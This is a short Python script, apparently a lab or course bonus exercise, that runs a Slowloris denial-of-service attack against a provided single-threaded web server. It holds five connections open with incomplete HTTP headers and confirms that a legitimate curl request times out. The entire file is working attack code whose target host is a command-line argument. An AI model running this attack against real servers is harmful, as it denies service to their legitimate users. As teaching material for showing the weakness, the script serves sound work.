# bonus_crash.py - Bonus: Denial-of-Service (Slowloris) against provided web_server
# Demonstrates how an incomplete HTTP request blocks the single-threaded web_server
# and starves all legitimate clients (causes curl/browser requests to time out).
import socket
import subprocess
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8083

print(f"[*] Target: http://{HOST}:{PORT}/")
print("[*] Opening Slowloris connections (sending partial HTTP head without \\r\\n\\r\\n)...")

held = []
for i in range(5):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"GET / HTTP/1.0\r\nHost: localhost\r\n")  # never sends final \r\n
    held.append(s)
    print(f"    [+] Connection {i+1} holding server in read_head() 5s timeout...")

print("[*] Testing legitimate client (curl.exe --max-time 3) while attack is active...")
res = subprocess.run(
    ["curl.exe", "-sS", "--max-time", "3", f"http://{HOST}:{PORT}/"],
    capture_output=True, text=True
)
print(f"[!] Legitimate client exit code: {res.returncode}")
print(f"[!] Legitimate client error: {res.stderr.strip()}")

for s in held:
    s.close()
print("[*] Attack connections closed.")
